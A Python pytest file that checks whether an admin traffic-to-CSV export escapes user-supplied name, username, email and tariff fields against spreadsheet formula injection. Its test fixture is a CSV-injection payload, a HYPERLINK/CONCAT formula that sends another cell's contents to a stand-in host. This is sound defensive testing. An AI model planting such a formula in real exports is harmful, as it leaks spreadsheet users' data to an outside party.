"""Выгрузка трафика в CSV не оставляет формул в ячейках.

Имя, ник и почту задаёт сам пользователь. Ячейка, начинающаяся с ``=``, ``+``,
``-`` или ``@``, в Excel и LibreOffice становится формулой. Такие значения
экранируются тем же правилом, что и выгрузка журнала действий.
"""

from __future__ import annotations

import csv
import io
from types import SimpleNamespace
from unittest.mock import AsyncMock

import pytest

from app.cabinet.routes import admin_traffic
from app.cabinet.schemas.traffic import ExportCsvRequest
from app.utils.csv_safety import sanitize_csv_cell


FORMULA = '=HYPERLINK(CONCAT("https://x.example/?",B2),"open")'


class _Bot:
    def __init__(self, sink: dict):
        self._sink = sink

    async def __aenter__(self):
        return self

    async def __aexit__(self, *exc):
        return False

    async def send_document(self, chat_id, document, caption):
        self._sink['bytes'] = document.data


@pytest.mark.asyncio
async def test_user_controlled_cells_are_escaped(monkeypatch):
    item = SimpleNamespace(
        user_id=1,
        telegram_id=100,
        username='@handle',
        email='+cmd@example.com',
        full_name=FORMULA,
        tariff_name='-Pro',
        subscription_status='active',
        traffic_limit_gb=0,
        device_limit=1,
        node_traffic={},
        total_bytes=0,
    )
    monkeypatch.setattr(admin_traffic, '_load_user_map', AsyncMock(return_value={1: object()}))
    monkeypatch.setattr(admin_traffic, '_aggregate_traffic', AsyncMock(return_value=({}, [])))
    monkeypatch.setattr(admin_traffic, '_build_enrichment', AsyncMock(return_value=({}, None)))
    monkeypatch.setattr(admin_traffic, '_build_traffic_items', lambda *args, **kwargs: [item])
    sink: dict = {}
    monkeypatch.setattr(admin_traffic, 'create_bot', lambda: _Bot(sink))

    await admin_traffic.export_traffic_csv(
        request=ExportCsvRequest(period=30), admin=SimpleNamespace(id=1, telegram_id=42), db=object()
    )

    rows = list(csv.DictReader(io.StringIO(sink['bytes'].decode('utf-8-sig'))))
    assert rows[0]['Full Name'] == "'" + FORMULA
    assert rows[0]['Username'] == "'@handle"
    assert rows[0]['Email'] == "'+cmd@example.com"
    assert rows[0]['Tariff'] == "'-Pro"
    assert rows[0]['Telegram ID'] == '100'


def test_shared_sanitizer_rules():
    assert sanitize_csv_cell('=1+1') == "'=1+1"
    assert sanitize_csv_cell('\t=1') == "'\t=1"
    assert sanitize_csv_cell('plain') == 'plain'
    assert sanitize_csv_cell('') == ''
